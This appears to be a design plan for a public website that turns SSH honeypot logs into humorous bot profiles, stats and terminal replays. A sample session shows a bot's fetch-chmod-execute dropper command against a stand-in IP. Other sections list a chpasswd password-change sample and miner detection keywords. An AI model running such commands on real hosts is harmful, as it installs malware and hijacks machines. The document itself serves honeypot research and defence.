# `bots.atomdrift.org` Master Plan (`cmd/master`)

> **A public museum of unsolicited bad decisions, rendered as raw terminal dumps.**

Status: **design / pre-implementation.**

`confuSSHion` already runs convincing, bizarre OS honeypots (`sparky-t4` Oracle Solaris 11.2 SPARC, `shredder` Haiku OS, `rv64-01` Debian RISC-V, `puffy-arm64` OpenBSD arm64, `beastie-01` FreeBSD amd64) and records full SSH metadata, auth attempts, channel requests, command transcripts, and Atomdrift Beamline verdicts.

This document outlines the architecture and the zaniest, most entertaining ways to turn those logs into **`bots.atomdrift.org`**—powered by a new `cmd/master` server in this repository that ingests *everything* from every deployed honeypot.

---

## 1. The Vibe: VT100 Police Blotter Meets Nature Documentary

The site should look and feel like an authentic terminal dump—fast, monospace, zero framework bloat, readable in a browser *or* piped straight through `curl`:

- **Browser-first, `curl`-friendly**: Every session has a `.txt` twin (`curl https://bots.atomdrift.org/s/<sid>.txt`), an asciinema `.cast` export (`asciinema play`), and `Accept: text/plain` support on `/stats` for an ASCII dashboard.
- **Retro Terminal Theme Toggle** (pure CSS variables, no heavy JS):
  1. **VT100 Phosphor Green** (default)
  2. **Amber CRT**
  3. **Sun Solaris CDE / OpenWindows**
  4. **Haiku BeOS Yellow-Tab Tribute**
- **Easter Eggs**:
  - `404`: `bash: /that/page: No such file or directory [exit 127]`
  - `robots.txt`: Polite snark for bots trying to scrape a website dedicated to mocking bots.
  - Rotating sarcastic HTTP headers (`X-Victim-Arch: sun4v (definitely Linux x86_64, keep trying)`).

---

## 2. The Session Page (`/s/<sid>`): Raw Terminal Dump + Clickable Dossier

Every session renders as a raw terminal log preceded by a box-drawn metadata dossier. **Every value in the header is a clickable pivot link** to filter all matching sessions.

```text
+------------------------------------------------------------------------------+
| ATOMDRIFT BOT BLOTTER :: INCIDENT #8f3a19c2   [raw .txt] [.cast] [▶ replay]  |
+------------------------------------------------------------------------------+
| SPECIES    "The apt-get Amnesiac" (#a4c91f02b8e1)   [1,248 sightings / 94 IP]|
| TAXONOMY   Botulus optimistus  |  Dignity: 1/10 (defeated by SunOS 5.11)     |
| SUSPECT    203.0.113.42  (AS12345 ExampleHost, NL)  [14 visits, 3 OSes]      |
| CREDENTIAL root : 123456  (password; 2 rejections before pity-login)         |
| VICTIM     sparky-t4  [Oracle Solaris 11.2 / sparc64]  via sensor-us-east    |
| CLIENT     SSH-2.0-libssh2_1.8.0  (aes128-ctr / dh-group14-sha1)             |
| SESSION    2026-12-04 22:01:12 UTC  |  4.2s  |  7 cmds  |  1 LLM halluc.     |
| LOOT       a94a8fe5... (/tmp/.x) -> HOSTILE [sha256.is]                      |
| BADGES     [WRONG-ARCH] [BLIND-SCRIPTER] [CHMOD-A-404] [PASSWORD-CRIME]      |
| ROAST      "Attempted apt-get on a 2014 Solaris SPARC box, downloaded an     |
|             HTTP 404 page, chmod +x'd it, and ran it anyway."                |
+------------------------------------------------------------------------------+
Last login: Fri Dec  4 22:01:12 2026 from 203.0.113.42
Oracle Corporation      SunOS 5.11      11.2    June 2014

root@sparky-t4:~# uname -m; lscpu; apt-get install -y curl
sun4v
-bash: lscpu: command not found
-bash: apt-get: command not found                                   [exit 127]
root@sparky-t4:~# wget http://198.51.100.9/x86_64 -O /tmp/.x && chmod +x /tmp/.x && /tmp/.x
--2026-12-04 22:01:14--  http://198.51.100.9/x86_64
HTTP request sent, awaiting response... 404 Not Found
...
```

### Terminal Dump Flourishes
- **Subtle error/exit markers**: Dim red `[exit 127]` tags right-aligned on failed commands, plus an optional toggleable timestamp gutter on the left.
- **One-click `[▶ Replay]`**: A tiny (~40-line) vanilla JS player that replays the transcript using the real recorded event timestamps (`1x`, `5x`, `20x`, or "skip awkward pauses"). Watching a bot hesitate for 3 seconds after Haiku rejects `systemctl` and then try `service` is pure slapstick.
- **Asciinema `.cast` export (`/s/<sid>.cast`)**: Generated on the fly from `events` timestamps (~20 lines of NDJSON) so visitors can replay any bot locally in their own terminal.
- **Shareable Chat Embeds + Dynamic Mugshot Cards**:
  - OpenGraph metadata: `og:title` = `"The apt-get Amnesiac" (root:123456 @ sparky-t4 Solaris SPARC — 7 cmds, 0 dignity)`, `og:description` = first lines of the terminal dump.
  - Dynamic SVG card (`/s/<sid>/card.svg`) rendered server-side in pure Go—a retro wanted-poster / terminal mugshot for Discord, Slack, and Bluesky embeds.
- **Collapsible "Forensic Nerds" Drawer** at the bottom: raw SSH channel requests (`pty-req`, `env`, `exec`, `window-change`), negotiated algorithms, and full rejected-auth pre-login trail from that connection.

---

## 3. Bot Personalities & The "Field Guide to Internet Pestilence" (`/bots`)

Most SSH bot traffic repeats the exact same scripts from thousands of rotating IPs. Instead of drowning visitors in duplicates, every session gets fingerprinted into a **Bot Personality** (`personality_hash`).

### Canonical Input Fingerprinting (`sort -u` + Noise Normalization)

Raw `sort -u` alone gets shattered by per-session random tokens (like shell-aliveness canaries or rotating C2 IPs). Before hashing, we run a deterministic canonicalizer over the session's command inputs (`login_command` + `cmd`/`scp`/`sftp` events):

1. Collect all non-empty command inputs; split compound lines on `\n` (and optionally `;` / `&&` / `||` tokens while preserving command structure).
2. Replace volatile literals with typed placeholders:
   - IPv4 / IPv6 addresses → `<IP>`
   - `http(s)://...` / `ftp://...` URLs → `<URL>`
   - Random temp filenames (e.g. `/tmp/.a8f19c`, `/dev/shm/x9k2m1`) → `<TMPFILE>`
   - Password-change secrets (`echo "root:Xy9!k2" | chpasswd`, `passwd`) → `<PASS>`
   - Random hex/numeric echo canaries (`echo 98127412`, 8+ hex char tokens) → `<TOKEN>`
   - Collapse repeated whitespace and trim.
3. Deduplicate and sort (`sort -u`), then SHA-256 → **`personality_hash`** (12-char hex prefix for `/bot/<hash>`).
4. Also store **`exact_hash`** (SHA-256 of raw un-normalized inputs) so we can still distinguish *"same bot strain, different C2 campaign."*

**Zero-command sessions** (login + instant disconnect) bypass the LLM and map to built-in static personalities keyed by behavior/client banner (e.g., *"The Doorbell Ditcher"*, *"The Silent Staring Contest"*, *"SFTP Window-Shopper"*).

### LLM-Powered Bot Naming & Nature-Documentary Bios

When a **brand-new `personality_hash`** arrives, an async background worker in `cmd/master` makes **one** call to the Atomdrift LLM router (reusing [pkg/llm/llm.go](file:///Users/t/src/confuSSHion/pkg/llm/llm.go)) with:
- The deduplicated canonical commands + a raw representative sample
- Actual outputs & error lines (`sun4v`, `apt-get: command not found`, `Haiku`, etc.)
- Victim OSes/hostnames it hit and any Beamline sample verdicts

The LLM returns structured JSON persisted in the `personalities` table:

```json
{
  "name": "The apt-get Amnesiac",
  "latin_name": "Botulus optimistus",
  "archetype": "Linux-Only Crypto Scout",
  "roast": "Walks into a 2014 Solaris SPARC server asking for apt-get and /proc/cpuinfo, receives four straight command-not-founds, and still tries to launch an x86_64 miner.",
  "dignity_score": "1/10 — defeated by SunOS 5.11",
  "signature_move": "Blindly chains 12 commands with semicolons and refuses to read stderr."
}
```

### Why This Rocks
- **Dirt-cheap LLM usage**: 1 call per *unique bot strain*, not per session. Thousands of repeat hits inherit the roast name instantly for $0.
- **Auto-Evolution**: Re-roast *once* when a personality hits 3+ distinct target OSes (or crosses 100 sightings) so its bio upgrades to mock its cross-platform stubbornness (*"Has now failed to run `apt-get` on Solaris, Haiku, AND OpenBSD"*).
- **Manual Override**: Pin/edit any personality's name or roast directly in SQLite if you come up with an even funnier nickname.
- **`NEW SPECIES` Badge + Optional `ntfy.sh` Alert**: Highlight newly discovered strains on the homepage, and optionally push a single [pkg/notify/notify.go](file:///Users/t/src/confuSSHion/pkg/notify/notify.go) alert *only* when a brand-new bot species is discovered—complete with its freshly minted roast name and link to `bots.atomdrift.org/bot/<hash>`.

### Handling Adaptive / Multi-OS Bots: Two Layers + "Alter-Ego" Linking

A single IP can behave differently on Solaris vs. Debian for two very different reasons: (1) an **adaptive bot** that inspects `uname -a` and branches per OS, or (2) a **shared IP** (NAT, compromised VPS, Tor exit) hosting unrelated bots. Rather than collapsing IP == Identity (which breaks on both rotating botnets and shared IPs), we keep two orthogonal layers and link OS-specific variants automatically:

1. **Behavior / Playbook (`personality_hash`)**: The `sort -u` hash of normalized commands in a session. Each distinct OS branch (e.g., full Linux dropper vs. Solaris early-abort) gets its own Field Guide entry and roast name.
2. **Suspect (`remote_ip`)**: One rap sheet showing **all behaviors performed by that IP, grouped by target OS ("Mood Swings by OS")**:
   ```text
   SUSPECT 203.0.113.42  [CHAMELEON] [OS-SNOB]
     on rv64-01 (Debian RISC-V)  -> "The Full Crypto-Miner Blitz" (#91c4e2)  [15x]
     on sparky-t4 (Solaris)      -> "The SunOS Panic-Quitter"     (#a4c91f)  [12x]
     on shredder (Haiku)         -> "The Haiku Blank Stare"       (#3d08bb)  [ 8x]
   ```
3. **Automatic "Alter-Ego" Linking (`personality_links`)**: Connect two distinct `personality_hash` behaviors as OS variants of the same bot family—without false merges on shared IPs—when they share strong non-command signals across different target OSes:
   - Same `(remote_ip, client_version)` + matching opening command(s) within 24h, **or**
   - Same extracted C2 host/URL, dropped sample SHA-256, or SSH public key.
4. **Sibling-Aware LLM Roasts**: When roasting a newly discovered behavior that already has an alter-ego linked on another OS, pass the sibling's roast name and OS into the LLM prompt so the bio can mock it directly (e.g., *"The Solaris-spooked alter ego of 'The Full Crypto-Miner Blitz'—runs 14 commands on Debian, flees SunOS in 0.8 seconds"*).

On `/bot/<hash>`, linked variants appear in an **"Alter Egos (Other OS Variants)"** box so visitors can jump straight between what the same bot does on Linux vs. Solaris vs. Haiku.

### The Field Guide (`/bots`)
A Pokedex / Mugshot Gallery of every discovered bot personality, sortable by **Most Sightings**, **Newest Species**, **Longest Confusion**, or **Most Unique IPs**:
- Roast Name + Fake Latin Binomial + Archetype
- Sightings count, Unique IPs, Preferred `user:password`, Victim OSes visited, Shame Badges
- Direct link to its **"Greatest Hit"** (highest-comedy-score session) and its canonical command signature

---

## 4. Zany & Entertaining Features

### A. Deterministic "Shame Badges" (Auto-Awarded on Ingest, Clickable Filters)
Zero-cost regex/heuristic tags computed when every session lands:

| Badge | Trigger |
| --- | --- |
| `WRONG-ARCH` | Ran `apt`/`yum`/`systemctl`/`lscpu`/`/proc/cpuinfo` or dropped an x86 ELF on Solaris SPARC, Haiku, OpenBSD, FreeBSD, or RISC-V |
| `BLIND-SCRIPTER` | Chained 5+ commands with `;` and kept ploughing ahead after errors |
| `CHMOD-A-404` | Downloaded a 404/HTML error or empty file and immediately `chmod +x`'d and executed it |
| `CRYPTO-BRO` | Immediately hunted for `nproc`, `lscpu`, `/proc/cpuinfo`, `xmrig`, `minerd`, or `stratum+tcp` |
| `BOT-VS-LLM` | Went off-script and spent 3+ turns arguing with the LLM fallback |
| `PASSWORD-CRIME` | Logged in with a top-50 awful credential (`root:123456`, `admin:admin`, `ubuntu:ubuntu`, etc.) |
| `CISCO-LOST-IN-UNIX` | Typed `enable`, `sh`, `system`, `shell`, or router CLI commands into a Unix shell |
| `PERSISTENT-NUISANCE` | Ate 10+ rejected auth attempts before getting let in (or never got in at all) |
| `DOORBELL-DITCHER` | Successfully logged in, sent zero commands, immediately disconnected |
| `TYPO-FIEND` | Botched basic commands (`unmae`, `whami`, `cd/tmp`) or sent raw HTTP/telnet framing over SSH |
| `LOOT-DONOR` | Generously donated a file >32 bytes that Atomdrift Beamline flagged as `hostile`/`suspicious` |
| `WORLD-TOURIST` | Same IP hit 3+ different OS personas (`sparky-t4`, `shredder`, `rv64-01`, etc.) and fell for all of them |
| `CHAMELEON` | Same IP + SSH client switched playbooks depending on which OS persona it landed on |
| `OS-SNOB` | Ran a full multi-command payload on Linux (`rv64-01`) but immediately bailed on Solaris, Haiku, or OpenBSD |

### B. "Passport Stamps" — Multi-OS World Tour Tracking
Half the comedy of `confuSSHion` is running multiple weird OSes simultaneously. On `/ip/<ip>` and `/bot/<hash>`, render an ASCII **"Honeypot Passport"** showing every victim OS that IP or bot strain has visited:

```text
PASSPORT STAMPS:
  [✓ SOLARIS 11 SPARC]  [✓ HAIKU R1/b5]  [✓ DEBIAN RISC-V]  [  OPENBSD ARM64]  [✓ FREEBSD AMD64]
  -> "4/5 honeypots fooled. Still hasn't read uname -a."
```

### C. Side-by-Side "Culture Shock Diff" (`/diff?bot=<hash>`)
Pick any bot personality that has hit 2+ different OS personas and render two raw terminal dumps **side by side**—e.g., watching the exact same bot script try its luck on `sparky-t4` (Solaris SPARC) on the left and `shredder` (Haiku) on the right.

### D. Hall of Shame & Superlative Awards (`/awards`)
Auto-computed trophy cabinet (All-Time / This Week / Today):
- **Longest Wild Goose Chase** — longest interactive session duration
- **Most `command not found`s in One Sitting** — highest exit-127 count in a single session
- **Best Bot-vs-LLM Fever Dream** — highest `llm_calls` in a single session
- **Most Stubborn Brute-Forcer** — most rejected passwords from one IP before giving up
- **Most Confidently Wrong Architecture** — longest session on a non-Linux/non-x86 persona
- **Artisanal Password of the Day** — weirdest password seen *exactly once* outside the top 1,000 dictionary words (surfaces hilarious human/bot quirks like `PleaseWork2026!` or `ilovemydog99`)
- **Bot of the Day** — featured session pinned at the top of the homepage

### E. Cute Stats & ASCII Infographics (`/stats` + Homepage Ticker Strip)
- **Most Optimistic Credentials** — Top `user:password` pairs (from *all* auth attempts, accepted + rejected) with ASCII bar graphs:
  ```text
  root:123456        ████████████████████  14,892  (11.2%)
  root:root          ███████████████░░░░░  11,204  ( 8.4%)
  admin:admin        ██████████░░░░░░░░░░   7,611  ( 5.7%)
  ubuntu:ubuntu      ██████░░░░░░░░░░░░░░   4,390  ( 3.3%)
  ```
- **Keys Under the Doormat** — Separate Top Usernames, Top Passwords, and **"Artisanal / 1-of-1 Passwords"** feed
- **Commands They Wished Existed** — Top `command not found` binaries broken down by victim OS
- **Victim Effectiveness Leaderboard** — Which fake OS wastes the most bot-seconds per visit
- **SSH Client Banner Zoo** — `SSH-2.0-Go`, `libssh2`, `paramiko`, `PuTTY`, plus spoofed/weird banners
- **Comedy Counters** (live ticker at the top of `/`):
  - *"412h 18m of bot CPU time wasted"*
  - *"92,418 `command not found`s politely delivered"*
  - *"319 malware samples confiscated"*
  - *"47 distinct bot species catalogued"*

### F. Live Police Scanner (`/live`)
An optional Server-Sent Events (`text/event-stream`) page streaming live auth rejections and newly closed sessions like a quiet late-night police scanner—pure Go `http.Flusher`, zero WebSocket dependencies:
```text
22:14:01  REJECT   185.220.101.4  root:toor        -> sparky-t4 (Solaris)
22:14:02  REJECT   185.220.101.4  root:123456      -> sparky-t4 (Solaris)
22:14:04  LOGIN    185.220.101.4  root:password    -> sparky-t4 (Solaris)
22:14:09  CLOSED   185.220.101.4  "The apt-get Amnesiac" (4.8s, 6 cmds, 4 errors) [view]
```

---

## 5. Browsing & Pivot Routes

User-supplied values like passwords often contain `/`, `%`, spaces, or arbitrary UTF-8, so all arbitrary-string filters use query parameters (while clean entities also get friendly vanity URLs):

| Route | Purpose |
| --- | --- |
| `/` | Homepage: live ticker strip, "Bot of the Day", and session feed (defaults to **Interesting / commands > 0**, with toggle for `[unique species]` / `[all including drive-bys]`) |
| `/s/<sid>` | Raw terminal dump + clickable dossier header + replay + forensic drawer |
| `/s/<sid>.txt` | Pure `text/plain` raw terminal dump (great for `curl`) |
| `/s/<sid>.cast` | Asciinema v2 recording for local terminal playback |
| `/s/<sid>/card.svg` | Shareable wanted-poster SVG embed card |
| `/bots` | Field Guide / Mugshot Gallery of all discovered bot personalities |
| `/bot/<hash>` | Personality dossier: LLM roast, Latin name, passport stamps, IPs, creds, canonical commands, sessions |
| `/ip/<ip>` | Suspect rap sheet: ASN/country/rDNS, passport stamps, passwords tried, badges, sessions |
| `/host/<hostname>` | Victim dossier (`sparky-t4`, `shredder`, `rv64-01`, etc.): stats + sessions |
| `/sessions` | Universal faceted browser: `?ip=&user=&password=&cred=&host=&os=&client=&badge=&bot=&q=&interesting=1` (backed by SQLite FTS5 for `q`) |
| `/stats` (`/stats.txt`) | Cute stats: top `user:password` combos, artisanal passwords, top missing commands, client zoo, victim leaderboard |
| `/awards` | Hall of Shame superlatives |
| `/diff` | Side-by-side culture shock comparison of a bot across two OS personas |
| `/samples` | Confiscated loot table linking SHA-256s to `https://sha256.is/<hash>` + Beamline verdicts + sessions |
| `/live` | Real-time SSE police scanner |

---

## 6. Architecture: Honeypots → `cmd/master` (`bots.atomdrift.org`)

Everything stays in this single Go module (`CGO_ENABLED=0`, pure Go + `modernc.org/sqlite`), matching `confuSSHion`'s existing style and hardened systemd deployment model.

### Package Layout

```text
cmd/master/                # Master server entrypoint (bots.atomdrift.org)
pkg/ingest/                # Shared wire JSON types + gzip HTTP client + durable honeypot syncer
pkg/master/
  store/                   # Master SQLite schema (WAL + FTS5 + pre-aggregated stats rollups)
  fingerprint/             # Command canonicalizer, sort -u personality_hash, exact_hash
  badges/                  # Deterministic Shame Badges + Comedy Score calculator
  roast/                   # Async LLM worker (uses pkg/llm) to name/roast new personalities
  geoip/                   # Optional offline MMDB (GeoLite2/IPInfo) ASN + country enrichment
  web/                     # Server-rendered terminal HTML, .txt, .cast, SVG cards, SSE /live, ingest API
deploy/systemd/
  confusshion-master.service
hacks/
  deploy-master.sh
```

### Wire Protocol (Send Everything, Never Block SSH)

All ingest endpoints require `Authorization: Bearer <sensor-token>` (tokens map to a sensor name/label on the master) and accept `Content-Encoding: gzip` JSON bodies:

1. **`POST /api/v1/ingest/session`** — Uploaded when any SSH/SCP/SFTP session closes (and periodically for marathon sessions > 5 min).
   - Payload: `sensor`, `session` (all metadata + `rx_bytes`/`tx_bytes` + `connection_id`), `events`, `auth_attempts` for that `connection_id`, `ssh_requests`, and `sample_refs` (SHA-256, op, path, command, size, cached Beamline verdict JSON — **never raw malware bytes**).
   - Idempotent upsert keyed on `(sensor, sid)` so retries never duplicate data.
   - Note: Also wire `h.onSessionEnd(sess)` into `SFTPHandler` in [pkg/holodeck/session_handler.go](file:///Users/t/src/confuSSHion/pkg/holodeck/session_handler.go) so SFTP sessions upload identically to shell/exec/SCP sessions.

2. **`POST /api/v1/ingest/auth`** — Batched every ~30s (or every 200 attempts) for **all** `auth_attempts` (including rejected brute-force guesses that never open a shell).
   - Keeps the `user:password` leaderboards, artisanal password feed, and per-IP persistence counters 100% accurate without making an HTTP request per SSH auth try.
   - Idempotent on `(sensor, local_auth_id)` so retries are safe.

3. **`POST /api/v1/ingest/verdict`** — Lightweight update sent when Atomdrift Beamline finishes analyzing a sample *after* the session already closed, updating the verdict badge on `bots.atomdrift.org` retroactively.

### Durable Outbox on Honeypots
- Add lightweight sync tracking in [pkg/store/store.go](file:///Users/t/src/confuSSHion/pkg/store/store.go):
  - `sync_state` key-value table (tracks `last_auth_id` cursor) + `synced_at` column on `sessions` (migrated safely on `Open`).
- New honeypot flags in [main.go](file:///Users/t/src/confuSSHion/main.go):
  - `--master-url` (e.g. `https://bots.atomdrift.org`, empty disables)
  - `--master-token-file` (falls back to `MASTER_TOKEN`)
  - `--sensor-name` (defaults to host/persona name)
- Reuses the bounded async worker + exponential backoff pattern from [pkg/atomdrift/atomdrift.go](file:///Users/t/src/confuSSHion/pkg/atomdrift/atomdrift.go). If `bots.atomdrift.org` restarts or is unreachable, sessions and auth batches stay safely in the honeypot's SQLite DB and catch up automatically on reconnect.

### Master Storage & Performance (`pkg/master/store`)
- Single SQLite database in `WAL` mode (pure Go `modernc.org/sqlite`), separate read/write pools or serialized writer + concurrent readers so web traffic never stalls on ingest.
- **FTS5 virtual table (`events_fts`)** indexing session commands and outputs for instant `/sessions?q=...` search.
- **`personality_links` table** (`hash_a`, `hash_b`, `reason`, `evidence`, `first_seen`, `count`) recording automatic alter-ego links across OSes via `(remote_ip, client_version, opening_hash)`, shared C2 host, shared sample SHA-256, or shared SSH public key.
- **Pre-aggregated rollup tables** updated inside the ingest transaction:
  - `cred_stats(user, password, accepted_count, rejected_count, last_seen)`
  - `ip_stats(remote_ip, first_seen, last_seen, auth_count, session_count, hosts_json, country, asn, as_org)`
  - `missing_cmd_stats(os, command, count)`
  - `global_counters(key, value)` (total wasted bot-seconds, total exit-127s, total samples, etc.)
  - Result: `/stats` and homepage tickers stay instant even after millions of brute-force auth attempts.

### Public-Facing Safety & Hygiene
- **Never store or serve raw malware payloads** on `bots.atomdrift.org`—only hashes, filenames, sizes, and Beamline verdicts linked to `https://sha256.is/<sha256>`.
- **Terminal & HTML Sanitization**:
  - Strict `html/template` escaping + strict CSP (`default-src 'none'; style-src 'unsafe-inline'; script-src 'self'`).
  - Strip dangerous terminal escape sequences (OSC clipboard/title/hyperlink injection, cursor-repositioning spoofing, raw binary garbage) while preserving clean printable terminal output.
  - Cap per-event output (e.g. 64 KB) and per-session total size (e.g. 512 KB) on ingest so a bot running `yes` or `cat /dev/urandom` can't blow up disk or memory.
- **Token Security**: Constant-time bearer token comparison (`crypto/subtle`), per-sensor token config file (`0600`), body size limits (`http.MaxBytesReader`), and per-IP/per-sensor rate limits.
- **Hardened Deployment**: `deploy/systemd/confusshion-master.service` (`DynamicUser=yes`, `PrivateUsers=yes`, `ProtectSystem=strict`, zero capabilities, localhost HTTP behind Caddy/nginx for `bots.atomdrift.org` TLS) + `hacks/deploy-master.sh` + `make run-master` / `make deploy-master`.

---

## 7. Implementation Phases

1. **Phase 1 — Wire Protocol & Honeypot Shipper**
   - [ ] `pkg/ingest` wire structs, gzip HTTP client, and async durable uploader.
   - [ ] Add `synced_at` / `sync_state` migration in `pkg/store` and wire `OnSessionEnd` (including `SFTPHandler`), auth batching, and verdict updates in `main.go`.
2. **Phase 2 — Master Ingest, Fingerprinting & Shame Engine**
   - [ ] `pkg/master/store` SQLite schema (sessions, events, auth, requests, samples, personalities, `personality_links`, badges, rollups, FTS5).
   - [ ] `pkg/master/fingerprint` canonicalizer (`sort -u` + literal normalization), opening-move extraction, C2 host extraction, alter-ego linker, and unit tests against real bot transcripts.
   - [ ] `pkg/master/badges` deterministic Shame Badges (including `CHAMELEON` / `OS-SNOB`) + Comedy Score calculator.
3. **Phase 3 — `cmd/master` Web UI & Pivots**
   - [ ] VT100 terminal-dump session view (`/s/<sid>`, `.txt`, `.cast`), clickable metadata header, and retro CSS themes.
   - [ ] Faceted browsing (`/sessions`, `/ip/<ip>`, `/host/<hostname>`, `/samples`) and cute stats (`/stats`, `/stats.txt`).
4. **Phase 4 — LLM Bot Roaster & Field Guide**
   - [ ] `pkg/master/roast` async worker using `pkg/llm` (with structured JSON parsing, graceful fallback, auto-evolution on multi-OS hits, and optional `ntfy` new-species alerts).
   - [ ] `/bots` Field Guide, `/bot/<hash>` personality dossiers, and ASCII Honeypot Passport Stamps.
5. **Phase 5 — Zany Polish & Deployment**
   - [ ] Vanilla JS `[▶ Replay]` player, `/awards` Hall of Shame, `/diff` Culture Shock side-by-side view, `/live` SSE police scanner, and `/s/<sid>/card.svg` wanted-poster cards.
   - [ ] Optional offline GeoIP/ASN MMDB enrichment.
   - [ ] `deploy/systemd/confusshion-master.service`, `hacks/deploy-master.sh`, `Makefile` targets (`run-master`, `deploy-master`), and full `-race` + `golangci-lint` clean pass.
